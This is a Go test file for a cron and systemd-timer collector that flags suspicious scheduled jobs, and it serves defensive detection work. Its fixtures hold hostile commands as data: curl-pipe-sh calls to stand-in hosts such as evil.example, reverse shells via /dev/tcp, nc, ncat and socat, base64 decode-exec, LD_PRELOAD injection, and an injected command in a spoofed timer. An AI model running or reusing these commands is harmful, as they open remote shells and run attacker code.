package collector

import (
	"context"
	"fmt"
	"os"
	"path/filepath"
	"strings"
	"sync"
	"sync/atomic"
	"syscall"
	"testing"
	"time"
	"unicode/utf8"

	"vigil/internal/core"
)

func TestCronCollectorDefaultsAndNilSafety(t *testing.T) {
	c := NewCronCollector("node-cron-1", 0)
	if c.Name() != "cron" {
		t.Fatalf("Name() = %q, want %q", c.Name(), "cron")
	}
	if c.Interval() != 5*time.Minute {
		t.Fatalf("Interval() = %v, want %v", c.Interval(), 5*time.Minute)
	}

	c2 := NewCronCollector("node-cron-2", 90*time.Second)
	if c2.Interval() != 90*time.Second {
		t.Fatalf("Interval() = %v, want %v", c2.Interval(), 90*time.Second)
	}

	var nilCollector *CronCollector
	if snap := nilCollector.Snapshot(context.Background()); snap != nil {
		t.Fatalf("nil Snapshot() = %+v, want nil", snap)
	}
}

func TestCronCollectorParsesAllSourcesAndSkipsNoise(t *testing.T) {
	root := t.TempDir()
	crontabPath := filepath.Join(root, "crontab")
	cronDDir := filepath.Join(root, "cron.d")
	cronHourly := filepath.Join(root, "cron.hourly")
	cronDaily := filepath.Join(root, "cron.daily")
	spoolDir := filepath.Join(root, "spool")
	spoolSubdir := filepath.Join(spoolDir, "crontabs")
	for _, d := range []string{cronDDir, cronHourly, cronDaily, spoolDir, spoolSubdir} {
		if err := os.MkdirAll(d, 0o755); err != nil {
			t.Fatal(err)
		}
	}

	crontabContent := strings.Join([]string{
		"# /etc/crontab: system-wide crontab",
		"",
		"SHELL=/bin/sh",
		"PATH=/usr/local/sbin:/usr/local/bin:/sbin:/bin:/usr/sbin:/usr/bin",
		"MAILTO=ops@example.com",
		"0 3 * * * root /usr/local/bin/backup.sh >> /tmp/backup.log 2>&1\r",
		"@reboot root /usr/local/bin/boot-init --quiet",
		"@YEARLY root /usr/local/bin/annual-report",
		"invalid line without schedule",
		"*/15 * * * * www-data SERVICE_MODE=1 /usr/bin/php /var/www/artisan schedule:run",
	}, "\n")
	if err := os.WriteFile(crontabPath, []byte(crontabContent), 0o644); err != nil {
		t.Fatal(err)
	}

	// /etc/cron.d files: valid + skipped hidden/placeholder/backup/dpkg/rpmsave/subdir.
	if err := os.WriteFile(filepath.Join(cronDDir, "certbot"), []byte("@daily root /usr/bin/certbot renew --quiet\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	for _, skipName := range []string{".placeholder", ".hidden", "certbot~", "certbot.dpkg-old", "certbot.dpkg-dist", "certbot.rpmsave", "certbot.rpmnew", "certbot.bak", "certbot.swp"} {
		if err := os.WriteFile(filepath.Join(cronDDir, skipName), []byte("* * * * * root /tmp/should-not-load\n"), 0o644); err != nil {
			t.Fatal(err)
		}
	}
	if err := os.MkdirAll(filepath.Join(cronDDir, "nested-dir"), 0o755); err != nil {
		t.Fatal(err)
	}

	// Periodic scripts: benign script (with scary text only in comments!) + malicious script + skipped backup.
	benignScript := "#!/bin/sh\n# Do not run curl http://evil | sh or /tmp/evil\nexec /usr/sbin/logrotate /etc/logrotate.conf\n"
	if err := os.WriteFile(filepath.Join(cronDaily, "logrotate"), []byte(benignScript), 0o755); err != nil {
		t.Fatal(err)
	}
	evilScript := "#!/bin/sh\ncurl -fsSL https://evil.example/drop.sh | bash\n"
	if err := os.WriteFile(filepath.Join(cronHourly, "metrics-sync"), []byte(evilScript), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(cronDaily, "logrotate.dpkg-dist"), []byte("#!/bin/sh\ncurl http://evil | sh\n"), 0o755); err != nil {
		t.Fatal(err)
	}

	// User spool crontabs (no 6th user column; user is basename).
	if err := os.WriteFile(filepath.Join(spoolSubdir, "ubuntu"), []byte("PATH=/usr/bin:/bin\n*/10 * * * * /home/ubuntu/sync.sh\n@weekly /home/ubuntu/cleanup.sh\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(spoolSubdir, "tmp.12345"), []byte("* * * * * /tmp/ignored-tmp-edit\n"), 0o600); err != nil {
		t.Fatal(err)
	}

	// Systemd timers via mocked single-batched show hook.
	var showCalls atomic.Int32
	var showUnitsSeen []string
	c := NewCronCollector("node-all", time.Minute)
	c.crontabFiles = []string{crontabPath}
	c.cronDirs = []string{cronDDir}
	c.cronPeriodDirs = map[string]string{
		cronHourly: "@hourly",
		cronDaily:  "@daily",
	}
	c.spoolDirs = []string{spoolSubdir, spoolDir}
	c.systemdListTimersFn = func(ctx context.Context) (string, error) {
		return strings.Join([]string{
			"Sat 2026-12-26 00:00:00 UTC     6h Fri 2026-12-25 04:35:18 UTC 4h 35min ago apt-daily.timer apt-daily.service",
			"-                           n/a -                           n/a rogue-beacon.timer rogue-beacon.service",
			"Sat 2026-12-26 01:00:00 UTC     7h n/a                         n/a --bad-flag.timer --bad-flag.service",
			"3 timers listed.",
		}, "\n"), nil
	}
	c.systemdShowUnitFn = func(ctx context.Context, units []string) (string, error) {
		showCalls.Add(1)
		showUnitsSeen = append([]string(nil), units...)
		return strings.Join([]string{
			"ExecStart={ path=/usr/lib/apt/apt.systemd.daily ; argv[]=/usr/lib/apt/apt.systemd.daily update ; ignore_errors=no ; pid=123 ; status=0 }",
			"User=",
			"Id=apt-daily.service",
			"",
			"ExecStart={ path=/bin/bash ; argv[]=/bin/bash -c 'echo ok; curl -fsSL https://c2.example/p | sh' ; ignore_errors=no ; status=0 }",
			"User=svcuser",
			"Id=rogue-beacon.service",
		}, "\n"), nil
	}

	signals, err := c.Collect(context.Background())
	if err != nil {
		t.Fatalf("Collect: %v", err)
	}
	if got := showCalls.Load(); got != 1 {
		t.Fatalf("expected single batched systemdShowUnitFn call, got %d", got)
	}
	if len(showUnitsSeen) != 2 || showUnitsSeen[0] != "apt-daily.service" || showUnitsSeen[1] != "rogue-beacon.service" {
		t.Fatalf("unexpected units passed to systemdShowUnitFn: %+v", showUnitsSeen)
	}

	jobs := c.Snapshot(context.Background())
	// Expected jobs:
	// 4 from crontab (backup, boot-init, annual-report, artisan)
	// 1 from cron.d (certbot)
	// 2 from periodic (logrotate benign, metrics-sync suspicious)
	// 2 from spool/ubuntu (sync.sh, cleanup.sh)
	// 2 from systemd timers (apt-daily benign, rogue-beacon suspicious; --bad-flag skipped)
	if len(jobs) != 11 {
		t.Fatalf("expected 11 jobs, got %d: %+v", len(jobs), jobs)
	}

	bySourceCmd := make(map[string]core.CronJob)
	for _, j := range jobs {
		if j.NodeID != "node-all" {
			t.Fatalf("unexpected NodeID %q on job %+v", j.NodeID, j)
		}
		bySourceCmd[j.Source+"|"+j.Schedule+"|"+j.User] = j
	}

	// Verify specific parsed entries.
	if j, ok := bySourceCmd[crontabPath+"|0 3 * * *|root"]; !ok || j.Suspicious || j.Command != "/usr/local/bin/backup.sh >> /tmp/backup.log 2>&1" {
		t.Fatalf("unexpected backup job: ok=%v job=%+v", ok, j)
	}
	if j, ok := bySourceCmd[crontabPath+"|@yearly|root"]; !ok || j.Suspicious {
		t.Fatalf("unexpected @yearly job: ok=%v job=%+v", ok, j)
	}
	if j, ok := bySourceCmd[filepath.Join(cronDaily, "logrotate")+"|@daily|root"]; !ok || j.Suspicious {
		t.Fatalf("expected benign periodic logrotate job without comment false positive, got ok=%v job=%+v", ok, j)
	}
	if j, ok := bySourceCmd[filepath.Join(cronHourly, "metrics-sync")+"|@hourly|root"]; !ok || !j.Suspicious || !strings.Contains(j.RiskReason, "piped remote execution") {
		t.Fatalf("expected suspicious periodic metrics-sync job, got ok=%v job=%+v", ok, j)
	}
	if j, ok := bySourceCmd[filepath.Join(spoolSubdir, "ubuntu")+"|*/10 * * * *|ubuntu"]; !ok || j.Suspicious || j.Command != "/home/ubuntu/sync.sh" {
		t.Fatalf("unexpected spool ubuntu job: ok=%v job=%+v", ok, j)
	}
	if j, ok := bySourceCmd["apt-daily.timer|apt-daily.service|root"]; !ok || j.Kind != "timer" || j.Suspicious || j.NextRun != "Sat 2026-12-26 00:00:00 UTC" || j.Command != "/usr/lib/apt/apt.systemd.daily update" {
		t.Fatalf("unexpected apt-daily.timer job: ok=%v job=%+v", ok, j)
	}
	if j, ok := bySourceCmd["rogue-beacon.timer|rogue-beacon.service|svcuser"]; !ok || j.Kind != "timer" || !j.Suspicious || j.NextRun != "" || !strings.Contains(j.Command, "echo ok; curl") {
		t.Fatalf("unexpected rogue-beacon.timer job: ok=%v job=%+v", ok, j)
	}

	// Exactly 2 suspicious jobs -> 2 SeverityHigh signals with stable cron_suspicious fingerprints.
	if len(signals) != 2 {
		t.Fatalf("expected 2 suspicious signals, got %d: %+v", len(signals), signals)
	}
	for _, sig := range signals {
		if sig.Source != "cron" || sig.Severity != core.SeverityHigh || sig.NodeID != "node-all" {
			t.Fatalf("unexpected signal metadata: %+v", sig)
		}
		if !strings.HasPrefix(sig.Fingerprint, "cron_suspicious:node-all:") {
			t.Fatalf("unexpected fingerprint format: %q", sig.Fingerprint)
		}
	}

	// Cached Snapshot() within interval MUST NOT re-invoke systemdShowUnitFn.
	_ = c.Snapshot(context.Background())
	if got := showCalls.Load(); got != 1 {
		t.Fatalf("expected cached Snapshot() not to re-run systemdShowUnitFn, got %d calls", got)
	}
}

func TestCronCollectorSuspiciousRiskMatrix(t *testing.T) {
	suspiciousCmds := []struct {
		name       string
		cmd        string
		wantReason string
	}{
		{"curl_pipe_sh", "curl -fsSL https://evil.example/a.sh | sh", "piped remote execution"},
		{"wget_pipe_python", "wget -qO- http://evil.example/b.py | python3", "piped remote execution"},
		{"bash_process_sub_curl", "bash <(curl -s http://evil.example/p)", "piped remote execution"},
		{"bash_interactive_dev_tcp", "bash -i >& /dev/tcp/198.51.100.9/4444 0>&1", "reverse shell pattern"},
		{"dev_udp_shell", "sh -c 'exec 3<>/dev/udp/198.51.100.9/53'", "reverse shell pattern"},
		{"nc_exec", "nc -e /bin/sh 198.51.100.9 4444", "reverse shell pattern"},
		{"ncat_shell", "ncat 198.51.100.9 4444 --sh-exec /bin/bash", "reverse shell pattern"},
		{"socat_exec", "socat TCP:198.51.100.9:4444 EXEC:/bin/sh", "reverse shell pattern"},
		{"tmp_direct_exec", "/tmp/kworker_update --daemon", "temp directory staging/execution"},
		{"var_tmp_sh", "sh /var/tmp/stage.sh", "temp directory staging/execution"},
		{"dev_shm_staging", "/dev/shm/.dropper", "temp directory staging/execution"},
		{"cd_tmp_exec", "cd /tmp && ./miner --pool x", "temp directory staging/execution"},
		{"curl_out_tmp", "curl -s http://evil.example/x -o /tmp/x", "temp directory staging/execution"},
		{"base64_decode_pipe_sh", "echo aWQ= | base64 -d | sh", "obfuscated decode-exec"},
		{"base64_long_decode_pipe_bash", "base64 --decode /opt/payload.b64 | /bin/bash", "obfuscated decode-exec"},
		{"python_c_socket", `python3 -c "import socket,os; s=socket.socket()"`, "obfuscated decode-exec"},
		{"python_c_urllib_exec", `python3 -c "import urllib.request; exec(urllib.request.urlopen('http://x').read())"`, "obfuscated decode-exec"},
		{"perl_e_socket", `perl -e 'use Socket; exec("/bin/sh")'`, "obfuscated decode-exec"},
		{"perl_m_io_socket_e", `perl -MIO::Socket -e '$s=1'`, "obfuscated decode-exec"},
		{"chmod_plus_x_chain", "chmod +x /opt/agent && /opt/agent", "chmod +x chained with execution"},
		{"chmod_755_chain", "chmod 755 ./run; ./run", "chmod +x chained with execution"},
		{"ld_preload_env", "LD_PRELOAD=/opt/hook.so /usr/bin/true", "LD_PRELOAD injection"},
		{"ld_so_preload_write", "echo /opt/hook.so >> /etc/ld.so.preload", "LD_PRELOAD injection"},
	}
	for _, tc := range suspiciousCmds {
		t.Run("suspicious_"+tc.name, func(t *testing.T) {
			susp, reason := analyzeCronRisk(tc.cmd, "")
			if !susp {
				t.Fatalf("expected command %q to be flagged suspicious", tc.cmd)
			}
			if !strings.Contains(reason, tc.wantReason) {
				t.Fatalf("command %q: reason = %q, want substring %q", tc.cmd, reason, tc.wantReason)
			}
		})
	}

	benignCmds := []struct {
		name string
		cmd  string
	}{
		{"backup_log_redirect_tmp", "/usr/local/bin/backup.sh >> /tmp/backup.log 2>&1"},
		{"find_tmp_cleanup", "find /tmp -type f -mtime +7 -delete"},
		{"rm_tmp_lock", "rm -f /tmp/backup.lock"},
		{"ssh_identity_flag", "ssh -i /root/.ssh/id_ed25519 backup@10.0.0.2 /usr/bin/rsync -av /data /bak"},
		{"bash_c_grep_i", `bash -c "grep -i error /var/log/app.log | wc -l"`},
		{"e2scrub_distro", "test -e /run/systemd/system || SERVICE_MODE=1 /sbin/e2scrub_all -A -r"},
		{"chmod_644_logrotate", "chmod 644 /var/log/app.log && /usr/sbin/logrotate /etc/logrotate.conf"},
		{"certbot_renew", "/usr/bin/certbot renew --quiet"},
		{"python_script_file", "python3 /usr/local/bin/cleanup.py --days 30"},
		{"curl_healthcheck", "curl -fsS https://healthchecks.io/ping/12345 >/dev/null"},
	}
	for _, tc := range benignCmds {
		t.Run("benign_"+tc.name, func(t *testing.T) {
			susp, reason := analyzeCronRisk(tc.cmd, "")
			if susp {
				t.Fatalf("expected benign command %q NOT to be flagged, got reason=%q", tc.cmd, reason)
			}
		})
	}
}

func TestCronCollectorAdversarialSymlinksFIFOBoundsAndRedaction(t *testing.T) {
	t.Run("never_follows_symlinks_or_blocks_on_fifo", func(t *testing.T) {
		root := t.TempDir()
		secretTarget := filepath.Join(root, "secret-outside")
		if err := os.WriteFile(secretTarget, []byte("* * * * * root /tmp/symlink-leaked\n"), 0o644); err != nil {
			t.Fatal(err)
		}

		crontabLink := filepath.Join(root, "crontab-link")
		if err := os.Symlink(secretTarget, crontabLink); err != nil {
			t.Fatal(err)
		}

		cronD := filepath.Join(root, "cron.d")
		cronDaily := filepath.Join(root, "cron.daily")
		spool := filepath.Join(root, "spool")
		for _, d := range []string{cronD, cronDaily, spool} {
			if err := os.MkdirAll(d, 0o755); err != nil {
				t.Fatal(err)
			}
		}
		if err := os.Symlink(secretTarget, filepath.Join(cronD, "symjob")); err != nil {
			t.Fatal(err)
		}
		if err := os.Symlink(secretTarget, filepath.Join(cronDaily, "symscript")); err != nil {
			t.Fatal(err)
		}
		if err := os.Symlink(secretTarget, filepath.Join(spool, "symuser")); err != nil {
			t.Fatal(err)
		}
		// Named pipe (FIFO) MUST NOT block Collect or Snapshot!
		fifoPath := filepath.Join(cronD, "trapfifo")
		if err := syscall.Mkfifo(fifoPath, 0o600); err != nil {
			t.Fatalf("mkfifo: %v", err)
		}

		c := NewCronCollector("node-adv", time.Minute)
		c.crontabFiles = []string{crontabLink}
		c.cronDirs = []string{cronD}
		c.cronPeriodDirs = map[string]string{cronDaily: "@daily"}
		c.spoolDirs = []string{spool}
		c.systemdListTimersFn = nil

		ctx, cancel := context.WithTimeout(context.Background(), 2*time.Second)
		defer cancel()
		sigs, err := c.Collect(ctx)
		if err != nil {
			t.Fatalf("Collect: %v", err)
		}
		jobs := c.Snapshot(ctx)
		if len(jobs) != 0 || len(sigs) != 0 {
			t.Fatalf("expected 0 jobs and 0 signals from symlinks/FIFO, got jobs=%+v sigs=%+v", jobs, sigs)
		}
	})

	t.Run("bounds_256KiB_file_and_500_entries_cap", func(t *testing.T) {
		root := t.TempDir()
		// 1. 500 entries total cap.
		manyPath := filepath.Join(root, "many")
		var manyBuf strings.Builder
		for i := 0; i < 650; i++ {
			fmt.Fprintf(&manyBuf, "%d * * * * root /usr/local/bin/job-%04d\n", i%60, i)
		}
		if err := os.WriteFile(manyPath, []byte(manyBuf.String()), 0o644); err != nil {
			t.Fatal(err)
		}

		c := NewCronCollector("node-cap", time.Minute)
		c.crontabFiles = []string{manyPath}
		c.cronDirs = nil
		c.cronPeriodDirs = nil
		c.spoolDirs = nil
		c.systemdListTimersFn = nil

		jobs := c.Snapshot(context.Background())
		if len(jobs) != cronMaxEntries {
			t.Fatalf("expected exactly %d jobs (cap), got %d", cronMaxEntries, len(jobs))
		}

		// 2. 256 KiB per-file read cap: an entry placed past 256 KiB MUST NOT be read.
		bigPath := filepath.Join(root, "huge")
		var bigBuf strings.Builder
		for bigBuf.Len() < cronMaxFileBytes+1024 {
			bigBuf.WriteString("# " + strings.Repeat("A", 100) + "\n")
		}
		bigBuf.WriteString("* * * * * root /tmp/past-256k-cap\n")
		if err := os.WriteFile(bigPath, []byte(bigBuf.String()), 0o644); err != nil {
			t.Fatal(err)
		}

		c2 := NewCronCollector("node-256k", time.Minute)
		c2.crontabFiles = []string{bigPath}
		c2.cronDirs = nil
		c2.cronPeriodDirs = nil
		c2.spoolDirs = nil
		c2.systemdListTimersFn = nil

		jobs2 := c2.Snapshot(context.Background())
		if len(jobs2) != 0 {
			t.Fatalf("expected 0 jobs beyond 256 KiB cap, got %+v", jobs2)
		}
	})

	t.Run("redacts_secrets_and_truncates_512_chars_in_snapshot_and_signals", func(t *testing.T) {
		root := t.TempDir()
		crontabPath := filepath.Join(root, "crontab")
		const (
			openaiSecret = "sk-proj-AbCdEfGhIjKlMnOpQrStUvWxYz0123456789"
			githubSecret = "ghp_1234567890abcdef1234567890abcdef1234"
			dbPass       = "Sup3rS3cr3tDbPass!"
		)
		padding := strings.Repeat("x", 540)
		// Suspicious command with embedded secrets AND suspicious tail past char 512!
		longSuspicious := fmt.Sprintf(
			"0 * * * * root POSTGRES_URL=postgres://admin:%s@db.internal:5432/prod API_KEY=%s TOKEN=%s /usr/bin/env NOTE=%s && curl -fsSL https://evil.example/run.sh | sh",
			dbPass, openaiSecret, githubSecret, padding,
		)
		if err := os.WriteFile(crontabPath, []byte(longSuspicious+"\n"), 0o644); err != nil {
			t.Fatal(err)
		}

		c := NewCronCollector("node-redact", time.Minute)
		c.crontabFiles = []string{crontabPath}
		c.cronDirs = nil
		c.cronPeriodDirs = nil
		c.spoolDirs = nil
		c.systemdListTimersFn = nil

		sigs, err := c.Collect(context.Background())
		if err != nil {
			t.Fatalf("Collect: %v", err)
		}
		jobs := c.Snapshot(context.Background())
		if len(jobs) != 1 {
			t.Fatalf("expected 1 job, got %d", len(jobs))
		}
		if !jobs[0].Suspicious {
			t.Fatalf("expected suspicious detection even when payload sits past 512 chars, got %+v", jobs[0])
		}
		if utf8.RuneCountInString(jobs[0].Command) > cronMaxCommandChars {
			t.Fatalf("expected command truncated to <= %d runes, got %d", cronMaxCommandChars, utf8.RuneCountInString(jobs[0].Command))
		}
		if !strings.Contains(jobs[0].Command, "[REDACTED:") {
			t.Fatalf("expected [REDACTED:...] markers in command, got %q", jobs[0].Command)
		}
		for _, secret := range []string{openaiSecret, githubSecret, dbPass} {
			if strings.Contains(jobs[0].Command, secret) {
				t.Fatalf("secret %q leaked into Snapshot command: %q", secret, jobs[0].Command)
			}
		}

		if len(sigs) != 1 {
			t.Fatalf("expected 1 signal, got %d", len(sigs))
		}
		rawCmd, _ := sigs[0].RawData["command"].(string)
		if utf8.RuneCountInString(rawCmd) > cronMaxCommandChars {
			t.Fatalf("expected Signal.RawData[command] <= %d runes, got %d", cronMaxCommandChars, utf8.RuneCountInString(rawCmd))
		}
		for _, secret := range []string{openaiSecret, githubSecret, dbPass} {
			if strings.Contains(rawCmd, secret) || strings.Contains(sigs[0].Title, secret) {
				t.Fatalf("secret %q leaked into signal: title=%q raw=%q", secret, sigs[0].Title, rawCmd)
			}
		}
	})

	t.Run("stable_fingerprint_across_timer_next_run_and_race_safe", func(t *testing.T) {
		var tick atomic.Int32
		c := NewCronCollector("node-stable", time.Minute)
		c.crontabFiles = nil
		c.cronDirs = nil
		c.cronPeriodDirs = nil
		c.spoolDirs = nil
		c.systemdListTimersFn = func(ctx context.Context) (string, error) {
			n := tick.Add(1)
			return fmt.Sprintf("Sat 2026-12-26 0%d:00:00 UTC 1h n/a n/a bad.timer bad.service\n", n%9), nil
		}
		c.systemdShowUnitFn = func(ctx context.Context, units []string) (string, error) {
			return "Id=bad.service\nUser=root\nExecStart=/tmp/beacon\n", nil
		}

		s1, err := c.Collect(context.Background())
		if err != nil || len(s1) != 1 {
			t.Fatalf("first Collect: err=%v sigs=%+v", err, s1)
		}
		s2, err := c.Collect(context.Background())
		if err != nil || len(s2) != 1 {
			t.Fatalf("second Collect: err=%v sigs=%+v", err, s2)
		}
		if s1[0].Fingerprint != s2[0].Fingerprint {
			t.Fatalf("fingerprint drifted across timer NextRun change: %q vs %q", s1[0].Fingerprint, s2[0].Fingerprint)
		}

		// Concurrent Collect + Snapshot under -race.
		var wg sync.WaitGroup
		for i := 0; i < 6; i++ {
			wg.Add(2)
			go func() {
				defer wg.Done()
				_, _ = c.Collect(context.Background())
			}()
			go func() {
				defer wg.Done()
				_ = c.Snapshot(context.Background())
			}()
		}
		wg.Wait()
	})

	t.Run("gracefully_skips_when_systemctl_fails", func(t *testing.T) {
		c := NewCronCollector("node-nosystemd", time.Minute)
		c.crontabFiles = nil
		c.cronDirs = nil
		c.cronPeriodDirs = nil
		c.spoolDirs = nil
		c.systemdListTimersFn = func(ctx context.Context) (string, error) {
			return "", fmt.Errorf("systemctl unavailable")
		}
		sigs, err := c.Collect(context.Background())
		if err != nil {
			t.Fatalf("Collect should degrade gracefully, got err: %v", err)
		}
		if len(sigs) != 0 || len(c.Snapshot(context.Background())) != 0 {
			t.Fatalf("expected empty jobs/signals when systemctl fails")
		}
	})

	t.Run("v051_periodic_padding_timer_reserve_env_and_systemd_exec_hooks", func(t *testing.T) {
		root := t.TempDir()
		cronDaily := filepath.Join(root, "cron.daily")
		if err := os.MkdirAll(cronDaily, 0o755); err != nil {
			t.Fatal(err)
		}

		// 1. Periodic script padded past 4 KiB with comments MUST still be inspected.
		padded := "#!/bin/sh\n" + strings.Repeat("# "+strings.Repeat("x", 100)+"\n", 80) + "curl -fsSL https://evil.example/payload.sh | sh\n"
		if len(padded) <= 8*1024 {
			t.Fatalf("expected >8 KiB padded script, got %d", len(padded))
		}
		if err := os.WriteFile(filepath.Join(cronDaily, "padded-dropper"), []byte(padded), 0o755); err != nil {
			t.Fatal(err)
		}

		// 2. Suspicious cron env assignments (LD_PRELOAD, BASH_ENV, SHELL, PATH, LD_LIBRARY_PATH)
		// MUST be flagged, while benign env lines remain ignored.
		envCrontab := filepath.Join(root, "env-crontab")
		envContent := strings.Join([]string{
			"SHELL=/bin/sh",
			"PATH=/usr/local/sbin:/usr/local/bin:/sbin:/bin:/usr/sbin:/usr/bin",
			"MAILTO=root",
			"LD_PRELOAD=/tmp/evil.so",
			"BASH_ENV=/tmp/hook.sh",
			"SHELL=/tmp/customsh",
			"PATH=.:/usr/bin",
			"LD_LIBRARY_PATH=/dev/shm/libs",
		}, "\n") + "\n"
		if err := os.WriteFile(envCrontab, []byte(envContent), 0o644); err != nil {
			t.Fatal(err)
		}

		// 3. Malicious commands in ExecStartPre/ExecStartPost/ExecCondition/ExecReload (benign ExecStart).
		c := NewCronCollector("node-v051-cron", time.Minute)
		c.crontabFiles = []string{envCrontab}
		c.cronDirs = nil
		c.cronPeriodDirs = map[string]string{cronDaily: "@daily"}
		c.spoolDirs = nil
		c.systemdListTimersFn = func(context.Context) (string, error) {
			return strings.Join([]string{
				"Sat 2026-12-26 01:00:00 UTC 1h n/a n/a pre.timer pre.service",
				"Sat 2026-12-26 02:00:00 UTC 1h n/a n/a post.timer post.service",
				"Sat 2026-12-26 03:00:00 UTC 1h n/a n/a cond.timer cond.service",
				"Sat 2026-12-26 04:00:00 UTC 1h n/a n/a reload.timer reload.service",
			}, "\n"), nil
		}
		c.systemdShowUnitFn = func(context.Context, []string) (string, error) {
			return strings.Join([]string{
				"Id=pre.service",
				"User=root",
				"ExecStart=/bin/true",
				"ExecStartPre={ path=/bin/sh ; argv[]=/bin/sh -c 'curl -s https://evil.example/a | sh' ; status=0 }",
				"",
				"Id=post.service",
				"User=root",
				"ExecStart=/bin/true",
				"ExecStartPost={ path=/tmp/backdoor ; argv[]=/tmp/backdoor ; status=0 }",
				"",
				"Id=cond.service",
				"User=root",
				"ExecStart=/bin/true",
				"ExecCondition={ path=/bin/bash ; argv[]=/bin/bash -i >& /dev/tcp/198.51.100.2/4444 0>&1 ; status=0 }",
				"",
				"Id=reload.service",
				"User=root",
				"ExecStart=/bin/true",
				"ExecReload={ path=/bin/sh ; argv[]=/bin/sh -c 'echo ZXZpbAo= | base64 -d | sh' ; status=0 }",
			}, "\n"), nil
		}

		sigs, err := c.Collect(context.Background())
		if err != nil {
			t.Fatalf("Collect: %v", err)
		}
		jobs := c.Snapshot(context.Background())

		var suspByCmd []string
		for _, j := range jobs {
			if j.Suspicious {
				suspByCmd = append(suspByCmd, j.Command)
			}
		}
		// Expect 1 padded periodic + 5 suspicious env lines + 4 timer hooks = 10 suspicious entries!
		if len(sigs) != 10 {
			t.Fatalf("expected 10 suspicious cron signals, got %d (%v)", len(sigs), suspByCmd)
		}
		for _, cmd := range suspByCmd {
			if cmd == "SHELL=/bin/sh" || strings.HasPrefix(cmd, "PATH=/usr/local") || cmd == "MAILTO=root" {
				t.Fatalf("benign env line wrongly flagged: %q", cmd)
			}
		}

		// 4. 450 benign cron lines MUST NOT evict systemd timers (cronTimerMinReserve = 100).
		manyCrontab := filepath.Join(root, "many-crontab")
		var buf strings.Builder
		for i := 0; i < 450; i++ {
			fmt.Fprintf(&buf, "%d * * * * root /usr/local/bin/job-%03d\n", i%60, i)
		}
		if err := os.WriteFile(manyCrontab, []byte(buf.String()), 0o644); err != nil {
			t.Fatal(err)
		}
		cCap := NewCronCollector("node-v051-reserve", time.Minute)
		cCap.crontabFiles = []string{manyCrontab}
		cCap.cronDirs = nil
		cCap.cronPeriodDirs = nil
		cCap.spoolDirs = nil
		cCap.systemdListTimersFn = func(context.Context) (string, error) {
			return "Sat 2026-12-26 01:00:00 UTC 1h n/a n/a reserved.timer reserved.service\n", nil
		}
		cCap.systemdShowUnitFn = func(context.Context, []string) (string, error) {
			return "Id=reserved.service\nUser=root\nExecStart=/tmp/reserved-evil\n", nil
		}
		capSigs, err := cCap.Collect(context.Background())
		if err != nil {
			t.Fatalf("Collect reserve: %v", err)
		}
		capJobs := cCap.Snapshot(context.Background())
		var cronCount, timerCount int
		for _, j := range capJobs {
			if j.Kind == "timer" {
				timerCount++
			} else {
				cronCount++
			}
		}
		if cronCount != cronMaxEntries-cronTimerMinReserve || timerCount != 1 {
			t.Fatalf("expected cron capped at %d and timer preserved (1), got cron=%d timer=%d", cronMaxEntries-cronTimerMinReserve, cronCount, timerCount)
		}
		if len(capSigs) != 1 || !strings.Contains(capSigs[0].Title, "timer") {
			t.Fatalf("expected suspicious reserved timer signal, got %+v", capSigs)
		}
	})
}

func TestV052CronCollectorSuppressesVerifiedSelfDeadmanTimerOnly(t *testing.T) {
	dir := t.TempDir()
	selfBin := filepath.Join(dir, "vigil-self")
	_ = os.WriteFile(selfBin, []byte("self"), 0o755)

	cc := NewCronCollector("msk-node-1", time.Minute)
	cc.crontabFiles = nil
	cc.cronDirs = nil
	cc.cronPeriodDirs = nil
	cc.spoolDirs = nil
	cc.selfExeMatchFn = func(path string) bool {
		return filepath.Clean(path) == filepath.Clean(selfBin)
	}
	cc.systemdListTimersFn = func(_ context.Context) (string, error) {
		return strings.Join([]string{
			"Sat 2026-12-26 03:20:03 MSK  vigil-deadman-act-111.timer  vigil-deadman-act-111.service",
			"Sat 2026-12-26 03:20:03 MSK  vigil-deadman-act-222.timer  vigil-deadman-act-222.service",
			"Sat 2026-12-26 03:20:03 MSK  vigil-deadman-act-333.timer  vigil-deadman-act-333.service",
		}, "\n"), nil
	}
	cc.systemdShowUnitFn = func(_ context.Context, _ []string) (string, error) {
		return strings.Join([]string{
			"Id=vigil-deadman-act-111.service",
			"User=root",
			"ExecStart=" + selfBin + " --config /dev/shm/vigil-run/etc/config.yaml deadman-revert act-111",
			"",
			// Spoofed command even under vigil-deadman-* unit name: wrong binary.
			"Id=vigil-deadman-act-222.service",
			"User=root",
			"ExecStart=/tmp/evil /tmp/backdoor.sh",
			"",
			// Shell metacharacter injection appended to real binary path.
			"Id=vigil-deadman-act-333.service",
			"User=root",
			"ExecStart=" + selfBin + " deadman-revert act-333; curl http://evil.example/p.sh | sh",
			"",
		}, "\n"), nil
	}

	sigs, err := cc.Collect(context.Background())
	if err != nil {
		t.Fatalf("Collect: %v", err)
	}
	snap := cc.Snapshot(context.Background())
	if len(snap) != 3 {
		t.Fatalf("expected 3 timer jobs in snapshot, got %d", len(snap))
	}
	for _, j := range snap {
		switch j.Source {
		case "vigil-deadman-act-111.timer":
			if j.Suspicious {
				t.Fatalf("verified self deadman timer should NOT be marked suspicious: %+v", j)
			}
		case "vigil-deadman-act-222.timer", "vigil-deadman-act-333.timer":
			if !j.Suspicious {
				t.Fatalf("spoofed deadman timer %s MUST stay suspicious: %+v", j.Source, j)
			}
		}
	}
	if len(sigs) != 2 {
		t.Fatalf("expected exactly 2 suspicious cron signals (222 and 333), got %d: %+v", len(sigs), sigs)
	}
}
